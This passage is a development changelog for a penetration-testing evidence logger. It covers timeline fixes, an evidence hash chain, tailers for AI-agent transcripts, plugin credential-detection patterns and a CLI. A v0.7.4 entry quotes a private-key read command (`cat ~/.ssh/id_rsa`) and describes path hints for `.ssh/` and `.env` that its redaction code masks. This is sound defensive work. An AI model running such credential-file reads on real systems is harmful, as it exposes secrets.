and the `system.cast_pruned` / `system.screenshot_pruned` audit events that
explain a deleted file were never written. Unit tests missed it because they
import `core/retention` directly and never go through the bundle. Now a static
import, like every other core module.

The justifying comment was also wrong: it claimed "same pattern as
recoverOrphanSessions above", but that is a static import.

### 5. HUD drifted left and clipped its content (P0-5)

Operator report: "content is mangled and it's in the wrong place". Three
defects in the `overlay:autosize` contract:

- **One-directional x correction.** The main side only ever slid the HUD
  *left* to keep a widening window on screen, never restoring it when the
  window narrowed. Measured: from `x=1309`, growing to 720px moved it to
  `x=1080`, and shrinking back to 440px left it at `x=1080` — a permanent
  229px drift, repeated on every scale change until it pinned against the
  screen edge. Now anchored to whichever display edge the HUD sits nearer, so
  width changes are symmetric.
- **Width was guessed.** `OverlayApp` reported `440 * scale (+44)`, which read
  the **raw** config value while the render clamps to `[0.75, 2]`, and could
  not know the real content width — a long external IP, a Wi-Fi name or an
  active pivot route all overflow 440px and were clipped by the panel's
  `overflow: hidden`. Now measured via `scrollWidth`, with the formula as a
  floor. The compact bar's redundant second `overflow: hidden` was removed so
  the measurement is possible; the panel above it already clips.
- **Hard 720px ceiling.** Settings offers HUD scale up to 1.5, which with
  emphasised IP needs ~726px — past the cap, guaranteed clipping. The ceiling
  now scales with the display (`max(720, 60% of the work area)`). The height
  ceiling had the same class of bug: it came from the **primary** display
  regardless of which screen the HUD was on. Both now resolve the HUD's actual
  display once and share it.

### 6. Docs: architecture, audit, roadmap, I/O design note

Four new pages under `docs/`, indexed from `docs/README.md`:

- **`ARCHITECTURE.md`** — process/layer model, startup order, schema and
  migration strategy, capture pipeline end to end, tailer host, evidence
  chain, export, plugin system, IPC conventions. Replaces the README's ASCII
  diagram, which predated the tailer host, plugin host, marketplace and cloud
  share.
- **`AUDIT-2026-08-08.md`** — the standing defect list, each item tagged
  verified/reported. P0 tier now closed; trust-model, presentation, test-
  coverage and doc-drift tiers remain open.
- **`ROADMAP.md`** — v0.9.4 → v1.0 with an explicit 1.0 gate, plus what is
  deliberately not planned.
- **`timeline-io-visibility.md`** — design note (proposed). Which sources
  capture input/output today, the seven gaps, and the `io_ref` sidecar +
  transcript-view proposal. Keeps the v0.6.47 invariant: bytes on disk, hash
  in the chain.

README's lane count (7/15 → 18) and MCP tool count (12 → 18) corrected against
the source.

### 7. macOS builds are Apple Silicon only

`electron-builder.yml` drops the `x64` mac target. Intel Macs are past the
point where an unsigned, unnotarised dev-tool build is worth the release
weight and the doubled artifact size. Windows x64 is unchanged. The in-app
updater reads only `tag_name` / `html_url`, so nothing downstream depends on
the removed asset names.

README's download table now tracks the current version instead of the
hard-coded v0.7.0 links it carried since that release.

### 8. `chain verify` no longer reports tampering on a fresh project

Found running RELEASE_CHECKLIST §13. `verifyLatestAnchor()` returns
`ok: false` when there is no anchor at all, which is correct as far as "nothing
has been verified" goes — but the consumers could not tell that apart from "the
anchor disagrees with the chain":

- the CLI printed **`MISMATCH — investigate`** and exited **2**, so
  `chain verify` was a permanent red in any CI gate until the first hourly
  anchor landed, and told the operator to investigate a non-problem;
- the MCP tool handed agents a bare `{ok: false}`, so an agent following the
  shipped `redlog-pentest` skill would report a broken evidence chain on a
  brand-new engagement.

The Settings panel already branched on `anchor === null` and got this right.
`verifyLatestAnchor()` now also returns `noAnchor`, and the CLI has its own
branch: `NO ANCHOR YET — nothing to verify against`, exit 0, pointing at
`chain anchor` and `chain verify --full`. The `ok` semantics are unchanged, so
no existing consumer shifts.

### 9. CLI smoke coverage

`redlog-cli` had no automated tests — `redlog-sign` was the only covered
binary, which is how §8 shipped. `e2e/cli-smoke.spec.ts` now drives 18
commands against a live app (whoami / status / health / mark / log / search /
recording pause+resume / quickmark add+list / screenshot / operators / chain
status+verify+verify --full+anchors / sanitize --dry-run / export bundle),
asserts `replay` refuses a non-builtin-terminal event by name, and asserts
`chain verify` stays exit 0 on a never-anchored project. Mirrors
RELEASE_CHECKLIST §13.

### Tested

- 439/439 unit tests green; `npm run build` clean.
- **26/26 E2E** (was 17). New: `e2e/timeline-geometry.spec.ts` (P0-1, P0-2,
  P0-3, P0-4), `e2e/hud-overlay.spec.ts` (P0-5) and `e2e/cli-smoke.spec.ts`.
- RELEASE_CHECKLIST §0, §13, §15 run clean and are now automated; i18n is
  764/764 aligned with no mojibake, all 669 static `t()` keys resolve, and the
  9 dynamic `t(\`…\`)` prefix families each resolve to real keys.
- Every fix A/B-verified: reverting it makes the corresponding test fail with
  the original symptom — `ReferenceError: os is not defined`, scroll container
  not found, dot at x=30976, `Cannot find module '../core/retention'`, window
  pinned at 720px.

## v0.9.3 — 2026-08-08
**Timeline UX push driven by v0.9.2's subagent design review.** Three
items shipped: the highest-signal design finding (agent-session
collapse), the highest-signal discoverability fix (`?` cheatsheet
modal), and a real correctness bug the review's function agent spotted.
All renderer-only; no DB / chain / event-shape changes.

### 1. `?` keyboard-shortcut cheatsheet (design-review top item)
- Global `?` keybinding + a visible `?` button in the header opens a
  modal listing every shortcut RedLog has shipped since v0.6.90 —
  grouped by task (filter / focus / timeline / detail / misc). Design
  agent graded discoverability **F**: `⌘K` palette, `f` focus chain,
  right-click drop-marker, Alt-click solo, and half a dozen others
  were invisible without a teammate.
- Modal reuses the ⌘K palette overlay pattern (backdrop click / Esc
  close, `?` toggles). 13 shortcut rows across 5 groups.
- +14 i18n keys per language (en + zh-TW).

### 2. Agent-session collapse toggle
- New header chip `⇗ collapse agent`. When on, per-turn agent event
  subtypes (user_message / assistant_message / tool_call / tool_result
  / thinking / compact_summary / tool_interrupted / away_summary) are
  dropped from the render pipeline. `transcript_snapshot` and
  `session_end` stay visible — the session-level view. A 500-turn
  Claude session goes from **500 dots → 2-4 dots** on the agent lane.
- Off by default (existing operators don't lose visibility on upgrade).
  Per-project persisted via localStorage. Hidden-count shown on the
  chip so the empty agent lane doesn't look broken.
- Deliberately simpler than a full "collapse into session-header
  dot" (which would require re-plumbing cluster / `_causes` / focus
  chain traversal). v0.9.4+ can layer the header-dot on top if
  operators want more.

### 3. `recording_paused` band-overwrite bug fix (correctness)
- Function-review agent spotted: two consecutive `recording_paused`
  events without a `recording_resumed` between them silently
  overwrote the first band, losing it. Now: the first band closes at
  the second pause's timestamp — both pause events stay visible in
  the track as adjacent bands. Audit-truthful (recording was paused
  twice, never resumed in between) rather than fabricating a resume.
- 1 file, ~15 lines, no test change (bands are visual — verified by
  operator eyeball on shipped DMG).

### Tested
- tsc clean; 439/439 tests green.
- Electron renderer changes; browser-preview verification path
  doesn't apply (no `window.redlog` in vite dev shell). Operator
  verifies by installing the shipped DMG.

## v0.9.2 — 2026-08-08
**Agent event operator UX polish.** Timeline agent events previously
rendered as bare `agent: user_message` labels — the actual prompt /
response text was only reachable via the raw-JSON toggle. Now the
lane row shows a role glyph + inline preview (truncated to 100 chars
with `…`), and the detail panel renders the full body with the same
collapsible/copy-full affordances shell command output uses.

### A — `eventTitle` case for `agent`
- Role-tagged one-liners per subtype: `❯ user: …` / `◂ asst: …` /
  `⚙ tool_name: hint` / `↩ result: …` / `💭 thinking` /
  `⇉ context compacted` / `⏹ tool interrupted` / `⌛ away summary`.
- Housekeeping subtypes (transcript_snapshot / session_end /
  transcript_compacted / schema_drift / parent_missing) get their
  own summary lines instead of the useless `agent: <subtype>` fallback.
- New `firstStringArg` helper reuses the built-in tool-command picker
  order (command, file_path, path, url, query, pattern) so what shows
  in the lane matches what the sensitive-path masking cache sees.

### B — `AgentTurnDetail` component
- Rendered in the detail panel for every `agent.*` event.
- user_message / assistant_message / thinking → `CollapsibleStream`
  on the `full` payload (falls back to `preview` when full absent),
  `startOpen`, correct byte size + truncated indicator, copy-full
  button for > 4 KB.
- tool_call → `CollapsibleStream` on pretty-printed `tool_input` JSON.
- tool_result → `CollapsibleStream` on `output`, byte-accurate against
  `output_length` from the emitter.
- Metadata grid: agent, session_id, model, tool_use_id,
  transcript_uuid, usage tokens, post_compact, is_sidechain.

### i18n
- +5 keys per language: `timeline.detail.agentUser` /
  `.agentAssistant` / `.agentThinking` / `.agentToolInput` /
  `.agentToolOutput`. en + zh-TW updated.

### Tested
- tsc clean; 439/439 tests green (no test regressions — this is a
  render-layer change, verifiable by installing the shipped DMG and
  clicking any recent agent event in Timeline).
- Renderer-only, no DB schema / chain shape change — pre-existing
  agent events land in the new UI unchanged on first upgrade.

## v0.9.1 — 2026-08-07
**Target extractor audit-trail attribution.** Mirrors v0.9.0's loot
pattern attribution to target-extractor plugins: when a plugin's
extractor rule matches a shell command, the resulting shell event now
carries `extractor_plugin_id` + `extractor_name` so an audit reviewer
can trace back to the exact plugin rule. Built-in extractors leave
the two fields unset — byte-identical shape for the built-in path,
no chain-hash regression.

### A — Attribution on shell events
- `TargetExtractorContribution` gains optional `name?: string` +
  `description?: string` fields (v0.9.0 A pattern applied to the
  extractor domain). Missing `name` defaults to `${cmd}#${index}`.
  ([`types.ts:60`](src/core/plugins/types.ts:60))
- New `extractTargetWithProvenance(cmd)` returns
  `{ host, pluginId?, extractorName? }`. `extractTarget(cmd)` is now
  a thin `.host` shim for callers that don't care about provenance
  (CDP target-id resolution).
  ([`target-extractor.ts:112`](src/core/target-extractor.ts:112))
- `api-server.ts` shell handler uses the provenance version and
  stamps `extractor_plugin_id` + `extractor_name` on shell event data
  when a plugin extractor matched.
- New `listExternalTargetExtractors()` snapshot API for future
  Settings ▸ Plugins UI + audit-bundle export.
- `recon-pack` example updated with `name` + `description`.

### Test coverage (+5)
- Plugin match carries pluginId + default `${cmd}#N` when name omitted.
- Built-in match leaves both fields undefined (chain-shape stable).
- Two plugins with the same cmd matcher are distinguishable at
  match time (plugin-registration order = first-match wins, falls
  through when extract regex doesn't fire).
- `listExternalTargetExtractors` snapshot exposes cmd/extract/name.
- `extractTarget` backward-compat shim still returns just the host.
- 434 → 439 tests, all green; tsc clean.

## v0.9.0 — 2026-08-07
**Loot pattern audit-trail attribution.** Third-party loot patterns
now carry per-match `plugin_id` + `pattern_name` on emitted events so
an audit reviewer can trace exactly which plugin's rule flagged a
given credential — the "who fired?" question was previously
unanswerable when two plugins both contributed patterns of the same
`type`. Minor bump because the `LootPatternContribution` schema
gained optional `name` / `description` fields; existing plugins
continue to work unchanged (older shape → `pattern_name` defaults to
`${type}#${index}`, still traceable).

### A — Attribution on matched loot events
- New optional fields on `LootPatternContribution`:
  `name?: string` (per-pattern identifier within the plugin) and
  `description?: string` (what the pattern is meant to detect).
  ([`types.ts:25`](src/core/plugins/types.ts:25))
- `LootDetector.findMatches` now stamps `pluginId` + `patternName` on
  matches from plugin-contributed patterns. Built-in matches carry
  neither field — event shape is **byte-identical** to pre-v0.9.0 for
  built-in loot, so no chain-hash regression.
  ([`loot-detector.ts:75`](src/core/loot-detector.ts:75))
- `LootDetector.emit` propagates the pair into the emitted event's
  `matches[]` entries: `{ type, confidence, preview, plugin_id?,
  pattern_name? }`.
- New `listExternalLootPatterns()` snapshot API returns
  `{ pluginId, patternName, type, pattern, flags, confidence,
  description }[]` for a future Settings ▸ Plugins pattern-list UI
  (v0.9.x) and for audit-bundle export.
- `recon-pack` example now demos the `name` + `description` fields.

### Test coverage (+4)
- Plugin-contributed matches carry `pluginId` + default
  `${type}#${index}` `patternName` when `name` omitted.
- Built-in matches leave both fields undefined (chain-shape stable).
- Two plugins registering the same `type` are distinguishable at
  match time.
- `listExternalLootPatterns` exposes name/description/flags for
  Settings + export.
- 430 → 434 tests, all green; tsc clean.

### What v0.9.0 does NOT do (defer to v0.9.x tail)
- No Settings ▸ Plugins UI to browse the pattern list (the snapshot
  API is ready; the UI ships when we land the Loot panel refresh).
- No invalid-regex advisory event — bad regexes are still silently
  skipped. Adding a `system` advisory event needs threading
  engagement/operator into `registerLootPatterns`; not worth it
  before there's a Settings surface to display it.
- v0.9.0 B (target-extractor attribution) + v0.9.0 C (bugbounty-
  lexicon example) queued for follow-up ships.

## v0.8.3 — 2026-08-07
**OpenCode live-tail closes the v0.8.1 known limitation.** A new
`adapter.init(host)` lifecycle hook + `host.emitTurns(...)` control
surface let adapters inject supplemental turns from sources the host
doesn't natively watch. OpenCode uses this to attach a secondary
chokidar watcher on `storage/part/` so tool_call/tool_result deltas
that land AFTER the msg stub was first observed now surface as
first-class audit events instead of waiting for a project re-open.

### A — `TailerAdapter.init(host)` + `HostControlSurface`
- New optional lifecycle hook `init?(host: HostControlSurface): void`
  fires once when the adapter is registered. Host guards against
  duplicate init on re-register; adapters clean up their own watchers.
- `HostControlSurface.emitTurns(agentKind, sessionId, turns[])` runs
  the injected turns through the same dedup (`redlogIdByUuid`),
  redaction, and chain-linking as `parseUnit`-produced turns.
- Re-emitting a turn with an already-seen uuid is a **safe no-op**
  (canonical idempotent-emit pattern). Emit into a session that
  hasn't been registered yet is silently dropped; adapter is expected
  to retry via its watcher.
- Emit respects `eventBus.paused` — no bypass of the recording gate.

### B — OpenCode `storage/part/` secondary watcher
- Adapter's `init` opens a chokidar watch on `<storage>/part/`.
- New / changed `prt_*.json` → parses via extracted `partToTurns`
  helper → calls `host.emitTurns('opencode', sessionID, turns)`.
- Handles both `add` (new part landing) and `change` (tool part
  rewritten from `pending` → `completed` with output). The tool_call
  is dedup-skipped on the second fire; only the newly-available
  tool_result actually emits.

### Test coverage (+7)
- `partToTurns` (6 unit tests): reasoning, pending tool, completed
  tool, text (no re-emit), unknown types, error status.
- `host.emitTurns` end-to-end: initial catch-up produces msg +
  tool_call only; injected delta lands as chain-linked tool_result;
  re-emitting the same uuid is dedup'd (no duplicate row).
- 423 → 430 tests, all green; tsc clean.

### Known limitation removed
v0.8.1 CHANGELOG's "OpenCode parts landing after msg stub not
re-scanned" — closed.

## v0.8.2 — 2026-08-07
**`tailers` plugin contribution type.** The `TailerAdapter` interface is
now a plugin contribution — bundled plugins can register transcript
adapters via `plugin.json` instead of a hard-coded main-init call.
Third-party (user-source) `tailers` are rejected with an advisory
until per-plugin isolation lands (v0.8.3+). No user-facing behaviour
change — the three in-tree adapters continue to register the same way.

### A — Interface additions
- `PluginContributes.tailers?: string` — manifest-relative path to a
  module that `export`s `const adapter: TailerAdapter`. Adding this
  key makes the plugin **🔴 privileged tier** (content-hash pinning +
  trust gate). ([`types.ts:118`](src/core/plugins/types.ts:118))
- New extension point `src/core/plugins/tailer-registry.ts` — main
  wires its `registerAdapter` / `unregisterAdapter` in at boot via
  `setTailerContributionSink(...)`. Duck-typed on the core side so
  `src/core/` has no dependency on `src/main/services/`.
- `contributions.ts::applyContributions` requires the tailer module,
  extracts `adapter.agentKind`, and hands off to the sink. On
  `removeContributions` the corresponding `unregisterAdapter` fires.

### v0.8.2 restriction — bundled only
User plugins that declare `tailers` produce a `console.warn` advisory
and are otherwise skipped. Rationale: `parseUnit` runs at
transcript-line rate and does sync fs I/O — the existing MCP-tool
`utilityProcess` isolation adds too much per-call overhead to be
practical here, and we won't ship user code in-process without a
proper sandbox. v0.8.3+ picks the isolation model (fast IPC worker
vs. per-plugin JS eval sandbox) and lifts the restriction.

### Test coverage (+4)
- `tailer plugin contribution → sink registration + withdrawal`
- `user-source plugin with tailers is REJECTED with no sink call`
- `plugin classified as privileged when only tailers present`
- `changing tailer code invalidates the pinned trust hash`
- 419 → 423 tests, all green; tsc clean.

### What v0.8.2 does NOT do
- No migration of in-tree adapters to `plugins/*` yet (task 277
  remains open; deferred to v0.8.3+ so the bundled-plugin pipeline can
  land alongside the isolation story).
- No marketplace UI changes for tailer plugins yet — the manifest
  schema is now aware, but the browse tab hasn't gained a filter chip.

## v0.8.1 — 2026-08-07
**Codex + OpenCode adapters on top of the v0.8.0 tailer host.** The
`TailerAdapter` interface established in v0.8.0 (and hardened in
v0.8.0.1) now proves out with two real-world adapters — a JSONL-line
adapter (Codex CLI) and a per-message-directory adapter with a split
metadata/content layout (OpenCode). Both are registered by default;
when the corresponding agent's on-disk transcript root is missing, the
adapter's watcher no-ops and the app degrades gracefully.

### A — Codex CLI adapter ([`adapters/codex.ts`](src/main/services/adapters/codex.ts))
- Watches `~/.codex/sessions/YYYY/MM/DD/rollout-*.jsonl`.
- Parses Codex's `{type: 'session_meta'|'response_item', payload}` wire
  format into RedLog's per-turn event shape.
- Ingests: `message` (role user/assistant/developer), `agent_message`,
  `user_message`, `function_call`, `function_call_output`, `reasoning`,
  `context_compacted`, `custom_tool_call`, `custom_tool_call_output`,
  `web_search_call`, `web_search_end`, `patch_apply_end`,
  `exec_command_end`.
- Ignores: `task_started`, `task_complete`, `thread_name_updated`,
  `token_count`.
- Codex has no wire-level `uuid`/`parentUuid`. We synthesise:
  - `function_call` → uuid `codex:fc:<call_id>`
  - `function_call_output` → uuid `codex:fco:<call_id>`, parentUuid
    `codex:fc:<call_id>` (chain-links the two)
  - everything else → uuid `codex:<sha256_short(raw_line)>`

### B — OpenCode adapter ([`adapters/opencode.ts`](src/main/services/adapters/opencode.ts))
- Watches `~/.local/share/opencode/storage/message/` (per-message-dir).
- Session dirs (`ses_<sid>`) are direct children (uses v0.8.0.1 B2's
  depth guard). Each msg stub `msg_<mid>.json` inside is one "unit".
- The msg stub carries only metadata; content lives in
  `storage/part/msg_<mid>/prt_*.json`. The adapter reads those sibling
  files via the v0.8.1 `parseUnit(raw, sourcePath)` API extension.
- cwd is looked up from `storage/session/<projectHash>/ses_<sid>.json`.
- One msg fans out into an ARRAY of turns via the new
  `parseUnit → ParsedTurn[]` return shape: the message body + one
  `thinking` per reasoning part + one `tool_call` + `tool_result` pair
  per tool part. All share `opencode:msg:<mid>` as parent so the
  intra-message chain stays intact.

### Interface additions
- `TailerAdapter.parseUnit` gains an optional second arg `sourcePath`
  so adapters with sibling-file layouts (OpenCode) can locate the
  companion path. JSONL adapters (Claude, Codex) ignore it.
- `parseUnit` may now return `ParsedTurn | ParsedTurn[] | null`;
  arrays flush in order and each element carries its own parentUuid.
  Existing single-turn adapters (Claude, Codex) unchanged.

### Test coverage
- +11 Codex parser tests (`test/codex-adapter.test.ts`)
- +10 OpenCode parser tests (`test/opencode-adapter.test.ts`)
- +1 OpenCode end-to-end integration test in the tailer test file
  (proves the whole chain: dir watch → msg stub read → part assembly →
  emit → chain link tool_call ← tool_result). 397 → 419 tests.

### Known limitation (deferred to v0.8.2+)
OpenCode part files that land AFTER the msg stub was first observed
are not re-scanned. Dedup keys off filename, and the msg dir doesn't
change when new part files land in the sibling `part/` tree — so
live-tail sees the msg only once with whatever parts existed at that
moment. For post-hoc audit review this is fine (parts remain complete
on disk); live streaming will get a secondary chokidar watch on
`storage/part/` in v0.8.2+.

### What v0.8.1 does NOT change
- No user-facing config for enabling/disabling individual adapters —
  the `agentTailer.enabled` toggle in Settings still gates all three
  as a group. Per-adapter toggles land with the `tailer` plugin
  contribution type (v0.8.2+).
- Third-party plugin loading of tailers is still deferred to v0.8.2+
  (task 276/277). Codex + OpenCode are in-tree.

## v0.8.0.1 — 2026-08-07
**Post-extraction patch batch (F1-F5).** Fixes two chain-integrity bugs
and three OpenCode-adapter blockers found by subagent review of the
v0.8.0 extraction. No new features; no user action required. `v0.8.0.1`
because these fixes should not be delayed to a feature release, and
`v0.8.0` had already tagged.

### Chain-integrity fixes
- **F1** — `compact_summary` events no longer carry `preview` / `full`
  / `full_length` / `has_thinking`. v0.8.0 accidentally added this
  Claude message payload branch to `compact_summary`, which changed
  the hash-input shape (and thus the chain) for every operator who
  ran `/compact`. Restored to the pre-v0.8.0 shape.
  ([`tailer-host.ts:368`](src/main/services/tailer-host.ts:368))
- **F2** — the test-mode `registerSession(source, cfg)` shim no longer
  emits spurious `agent.session_end` events for live sessions. Old
  shim called `configureHost(...)` which triggered a full watcher
  restart; new shim uses a `setHostConfig` helper that mutates cfg
  without touching sessions.
  ([`agent-transcript-tailer.ts:274`](src/main/services/agent-transcript-tailer.ts:274))

### OpenCode-adapter blockers (unblocks v0.8.1)
- **B1** — per-message-layout `add` handler now drives `catchUpSession`
  when a new msg file lands in a known session dir. Old code only
  routed `.jsonl` file adds; a new `msg_*.json` inside an OpenCode
  session dir would fire no handler.
- **B2** — `addDir` now only registers directories that are DIRECT
  children of the watched root. Old code called `registerSession` on
  every dir chokidar surfaced (up to depth 6), including the root
  itself, so OpenCode's `storage/message/` would have become a
  session named `"message"` and every nested subdir a spurious
  session.
- **B3** — session-map keys are namespaced by `${agentKind}:${sessionId}`.
  Old code keyed by bare sessionId, so a Codex `rollout-abc` and a
  Claude `rollout-abc` would silently collide.
  ([`tailer-host.ts:204`](src/main/services/tailer-host.ts:204))

### Small correctness / cleanup
- Sidecar-as-index seed for per-message adapters no longer clobbers
  the DB-seeded real event ids with a `'__seen__'` sentinel — the
  guard checks `!redlogIdByUuid.has(name)` before writing.
- `unlinkDir` handler for per-message layouts (session-dir removed →
  `unregisterSession`).
- +2 regression tests (compact_summary payload absence + shim
  no-restart behaviour).

## v0.8.0 — 2026-08-07
**Tailer host extraction.** Minor bump — architectural refactor of the
agent-transcript-tailer to separate generic infrastructure from
per-agent parsing via a `TailerAdapter` interface. Zero user-visible
change; sets up v0.8.1 (Codex + OpenCode adapters) and v0.8.2+
(third-party tailer plugin API) as small delta additions.

### A — `tailer-host.ts` extraction (new, ~640 LOC)
- Owns: chokidar dir-watch, sidecar `<projectDir>/agent-transcripts/`
  append, redaction (via `secret-redaction.ts`), insertEvent wrapping,
  `_causes` resolution (`Map<transcriptUuid, redlogEventId>` per
  session), pending-parent buffer (cap 100 / TTL 60s from v0.7.5 G2),
  sensitive-path masking via sibling tool_call cache (v0.7.4 F1),
  snapshot event emission, session lifecycle (register / unregister
  / chokidar unlink), pause gate (v0.7.3 A2 + v0.7.4 F4),
  self-exclusion via `.redlog-app-root`.
- Supports two adapter layouts via `perMessageDir: boolean`:
  - `false` (default): each matching file is a JSONL stream, one
    unit per line (Claude Code, Codex CLI).
  - `true`: each matching file is one unit (OpenCode's
    `~/.local/share/opencode/storage/message/*.json`).
- Sidecar for per-message layout is an append-only index of processed
  filenames — restart-safe by construction.

### Claude Code adapter refactor (`agent-transcript-tailer.ts`, ~250 LOC)
- Now a thin file: Claude-Code-specific `KNOWN_INGEST_TYPES` /
  `KNOWN_IGNORED_TYPES`, `parseTranscriptLine`, `readTranscriptCwd`,
  `subtypeForClaude` → assembled as `claudeCodeAdapter: TailerAdapter`.
- `configureAgentTailer` / `startAgentTailer` / `stopAgentTailer` are
  preserved as compat wrappers around the host's `configureHost` /
  `startHost` / `stopHost`, so `main/index.ts` is unchanged.
- File shrinks from 973 LOC → ~250 LOC. All 20 tailer tests unchanged
  and green.

### What v0.8.0 does NOT change
- No new adapters yet (Codex + OpenCode land in v0.8.1)
- No third-party plugin contribution type (deferred to v0.8.2+ if
  demand surfaces — for now Codex/OpenCode will be in-tree adapters
  against the same `TailerAdapter` interface, which already
  demonstrates the abstraction)
- Zero operator-visible behaviour change

Tests: 395/395 unit. Typecheck clean.

## v0.7.7 — 2026-08-07
Operator UX polish + Settings surface for the plugin-native tailer
roadmap. Three quick wins; no architectural change (v0.8.0 will do
the plugin extraction).

### U1 — Settings ▸ AI Agents tab
- New Settings tab (`Settings.tsx:107`) — toggles the built-in
  Claude Code tailer and its `emitThinking` flag from the UI. Pre-
  v0.7.7 the only way to disable the tailer was editing the config
  YAML or the hard-coded fallback in main. Config schema gains
  `agentTailer: { enabled, emitThinking }` with defaults `true` /
  `false` (`config.ts:178`). Panel also documents the
  `.redlog-app-root` self-exclusion mechanism so operators know
  they can commit that file to opt a repo out of tailing.
- Shape prepared for v0.8.0: the same tab will list all installed
  tailer plugins with per-plugin toggles when the plugin API lands.

### U2 — `is_sidechain` badge + Timeline indent for subagent turns
- `computeBadges` (`Timeline.tsx:381`) now attaches `↪` when
  `evt.agentType === 'agent' && data.is_sidechain === true`. The
  flag was already emitted by the tailer since v0.7.2 but never
  keyed off in the UI — pre-v0.7.7 dogfood surfaced this as
  operator-facing gap #2 (Task subagent subtrees were visually
  identical to main-thread turns).
- Single-event dots for subagent turns get a 12px right nudge
  (`subagentIndentPx`, `Timeline.tsx:387`) so a burst of parallel
  subagent turns visually hangs off its parent instead of clobbering
  it. Only applies to single-event dots (clusters already carry a
  count label so the visual grouping is already there).

### U3 — `agent.transcript_snapshot` detail panel "Open sidecar" button
- Detail panel now shows a cyan `Open sidecar` button whenever the
  selected event is `agent.transcript_snapshot` with a
  `snapshot_path` field (`Timeline.tsx:2454`). One click opens the
  archived JSONL in Finder/Explorer via the existing
  `data.revealPath` IPC. Pre-v0.7.7 the sidecar was only reachable
  by digging the path out of the raw JSON view.

## v0.7.6 — 2026-08-07
Second dogfood-defect batch. Re-installed v0.7.5 DMG, verified all
v0.7.5 fixes landed in the shipped bundle (parent_missing 0.8% → 0.09%,
Dashboard tile refreshed, no new `last-prompt` drift). Three more real
bugs surfaced in the same pass; fixed here.

### H1 — Two more line types silenced
- Real Claude Code line types `frame-link` (1×) + `pr-link` (7×) added
  to `KNOWN_IGNORED_TYPES` in `agent-transcript-tailer.ts`. Same fix
  as v0.7.5 G1 — the shipped bundle stops emitting 8 spurious
  `agent.transcript_schema_drift` advisories per open.

### H2 — Dashboard "chain 10396 ≠ events 28338" scary warning
- v0.7.5 G3 refreshed the events + loot count tiles on every incoming
  event but missed `chainLen`. After the tailer added ~18K events
  post-open, `chainLen` stayed at its mount snapshot (10396) while
  `eventCount` raced ahead (28338). Dashboard rendered the diff as
  a red `⚠ 證據鏈 10396 ≠ 事件 28338` warning even though sqlite
  says every one of the 28338 rows has a non-null hash. Added
  `chain.length()` to the same `refreshCounts` sweep — one line,
  Dashboard drift closes to 0.

### H3 — `sample BROKEN` shows event age
- Pre-v0.7.6 the Dashboard just said `sample BROKEN` when a random
  sample verify hit a hash mismatch. Dogfood surfaced the exact
  scenario the operator can't tell apart: a **6-day-old
  system/ip_transition row from 2026-08-01** (pre-tailer, pre-v0.7,
  probably an old shape variant our verifier doesn't try) trips the
  same UI as a fresh regression. Now:
  - `CaptureHealth.lastSampleBroken.eventTimestamp` carries the
    broken row's creation timestamp (`main/index.ts` looks it up via
    `queryEventById` before calling `noteSampleBroken`).
  - Dashboard renders `sample BROKEN (6d old)` / `(3h old)` /
    `(fresh)` so operator triage is one glance instead of a DB dive.
  - Root cause of THIS specific mismatch is still open — likely a
    shape variant our v0.6.88 hash-check list doesn't cover — but
    the UX now discloses the age so an operator knows it's not a
    live regression.

### Verified in v0.7.5 dogfood (unchanged in v0.7.6)
- Self-exclusion via `.redlog-app-root`: 0 events for the RedLog dev
  session UUID across 28K total events. Marker works.
- Tailer scale: 15 real Claude Code sessions from BugBounty tree →
  15,433 assistant + 12,236 user + 60 snapshot + 14 compact-summary
  events, 81 sidecar files, ~50MB, all hashed.

## v0.7.5 — 2026-08-07
Dogfood defect batch. Installed v0.7.4 DMG, opened Test-Engagement,
let the tailer ingest 10-15 real Claude Code sessions (~9922 agent
events, 81 sidecar files, ~50MB). Three real bugs surfaced; one
pre-existing chain-sample issue deferred (not tailer-caused).

### G1 — `last-prompt` schema drift silenced
- Claude Code writes a `last-prompt` line-type record; dogfood fired
  6 spurious `agent.transcript_schema_drift` advisories on it. Added
  to `KNOWN_IGNORED_TYPES` (`agent-transcript-tailer.ts`) — pointer
  metadata, correctly skipped without noise.

### G2 — Pending-parent buffer restored
- Dogfood surfaced **79 `transcript_parent_missing` advisories**. The
  v0.7.2 design's "parent-first, assert-and-skip" assumption is
  empirically wrong for Claude Code (adversarial-review agent flagged
  the risk; empirical data made it definite). Added
  `pendingByParentUuid: Map<uuid, Array<{turn, queuedAt}>>` with
  hard cap 100 entries + 60s TTL. Children whose parents haven't
  landed yet queue; when the parent lands, the queue flushes
  recursively (grand-children resolve). Buffer cap OR TTL hit → fall
  back to pre-v0.7.5 "emit without _causes + advisory once" so a
  malformed stream can't exhaust memory.
- Effect: the 79 dropped chain edges in the dogfood become live
  `_causes` links; Timeline focus-chain (`f` hotkey) walks whole
  agent conversations end-to-end.

### G3 — Dashboard event count refreshes on new events
- Dashboard "事件" tile fetched `getCount()` once at mount then never
  updated. After the tailer ingested ~10K events post-open, the tile
  stayed at 483 while the DB and status bar both showed 9073+. Added
  `getCount()` refresh (also `loot.getCount()`) to the existing
  `onNew` subscription. Cheap — v0.6.97 C's in-memory count cache
  serves the read from RAM, so per-event refresh is one number
  copy + one rerender.

### Deferred to v0.7.6+
- Historical event `4239af54-...` (2026-08-01, pre-v0.7.x) trips
  `chain_sample_broken` — hash doesn't match any known shape variant.
  Not tailer-caused; investigation deferred. Likely a schema variant
  from a pre-canonical era that our shape-attempt list is missing.

## v0.7.4 — 2026-08-07
Post-review defect batch. Seven fixes surfaced by two-axis code review
(standards + spec) of the v0.7.2 tailer + v0.7.3 hook-retirement work.
All defects, no new features.

### Correctness / security
- **F1** — `outputIfPathHiddenByCommand` now receives the sibling
  tool_call's actual command, not the tool_result's own output
  (`agent-transcript-tailer.ts:emitTurn`). Pre-v0.7.4 we passed
  `output` as both args and the helper checked the OUTPUT for
  `.ssh/` / `.env` — so `cat ~/.ssh/id_rsa` leaked key contents
  whenever they didn't happen to contain the literal path string.
  New per-session LRU cache `toolCommandByUseId` (cap 1000) memoises
  each tool_use's command so its later tool_result gets the right
  input to the hint check. Cache miss falls back to the old
  output-scans-itself behaviour, which is at least no worse than
  before.
- **F2** — Retention default `agentTranscripts.keepDays` flipped
  from 30 → 0 (keep forever unless opted in), matching
  cast/screenshot conventions (`retention.ts:110`). Belt-and-
  suspenders: `registerSession` now **seeds `redlogIdByUuid` from
  the events table at open time** (`agent-transcript-tailer.ts:registerSession`).
  If a sidecar is ever pruned (by policy, by disk pressure, by
  operator hand), the DB-side seed prevents every historical turn
  from being re-inserted as fresh chained events on next open.
- **F3** — `tool_input` redaction now deep-walks every string value
